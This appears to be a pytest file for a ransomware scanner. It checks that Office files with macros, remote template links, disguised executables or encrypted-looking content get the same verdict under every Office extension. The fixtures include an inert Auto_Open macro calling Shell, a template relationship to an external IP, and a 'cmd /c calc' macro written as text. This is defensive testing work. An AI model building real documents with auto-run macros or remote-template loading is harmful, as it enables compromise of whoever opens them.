"""CR-59: the same content gives the same answer under every Office ending. Each check had a
list of its own: a program called `tool.xlam` read `Clean`, a macro in `tool.xla` was never
read. Inert samples only."""

import random
import zipfile

import pytest

import RansomwareScanner as RS
from detectors.macro_analysis import MacroAnalyzer
from engine.config import DEFAULT_EXTENSIONS
from engine.office_types import ADD_INS, COMPOUND, OFFICE, ZIPPED
from tests.helpers import make_pe
from tests.test_scanner_integration import _config
from tests.vba_builder import office_file, project

MACRO = {"Module1": "Sub Auto_Open()\nShell y\nEnd Sub"}
_RELS = "http://schemas.openxmlformats.org/"


def _macro(path):
    path.write_bytes(office_file(MACRO) if path.suffix in ZIPPED else project(MACRO))


def _remote_template(path):
    with zipfile.ZipFile(path, "w") as z:
        z.writestr("[Content_Types].xml", "<Types/>")
        z.writestr("word/_rels/settings.xml.rels", (
            f"<Relationships xmlns='{_RELS}package/2006/relationships'><Relationship Id='r1' "
            f"Type='{_RELS}officeDocument/2006/relationships/attachedTemplate' "
            "Target='http://203.0.113.5/t.dotm' TargetMode='External'/></Relationships>"))


@pytest.mark.parametrize("make, endings, verdict, sign", [
    (_macro, OFFICE, "Critical", "macro_exec_primitive"),
    (_remote_template, ZIPPED, "High", "external_relationship"),
    (lambda path: path.write_bytes(make_pe()), OFFICE, "Critical", "disguised_executable"),
    (lambda path: path.write_bytes(random.Random(59).randbytes(70_000)), OFFICE, "High", "encrypted_content"),
], ids=["macro", "remote template", "program", "encrypted"])
def test_every_ending_is_checked_in_the_same_way(tmp_path, make, endings, verdict, sign):
    scanner = RS.RansomwareScanner(_config(tmp_path))
    found = {}
    for ending in sorted(endings):
        path = tmp_path / "scan" / f"budget{ending}"
        make(path)
        r = scanner.scan_file(str(path))
        signs = {c["indicator"] for c in r["score_breakdown"]["contributions"]}
        found[ending] = (r["verdict"], sign if sign in signs else sorted(signs))
    assert found == dict.fromkeys(sorted(endings), (verdict, sign))


def test_every_ending_is_offered_for_a_scan():
    assert OFFICE <= set(DEFAULT_EXTENSIONS)
    assert OFFICE >= ADD_INS and not ZIPPED & COMPOUND


def test_a_text_file_is_no_macro(tmp_path):
    """olevba takes every text for the source of a macro. A translation template (gettext) has the
    ending of an old PowerPoint template; Office shows such a file as text and runs nothing."""
    path = tmp_path / "scan" / "messages.pot"
    scanner = RS.RansomwareScanner(_config(tmp_path))
    path.write_text('msgid ""\nmsgstr ""\n\nmsgid "Runs on Document_Open"\nmsgstr ""\n', encoding="utf-8")
    r = scanner.scan_file(str(path))
    assert (r["verdict"], r["score_breakdown"]["contributions"]) == ("Clean", [])
    for ending in (".doc", ".xls", ".pot"):
        text = path.with_suffix(ending)
        text.write_text("Sub Document_Open()\n Shell \"cmd /c calc\"\nEnd Sub\n", encoding="utf-8")
        assert not MacroAnalyzer().analyze_file(str(text)).has_macros, ending
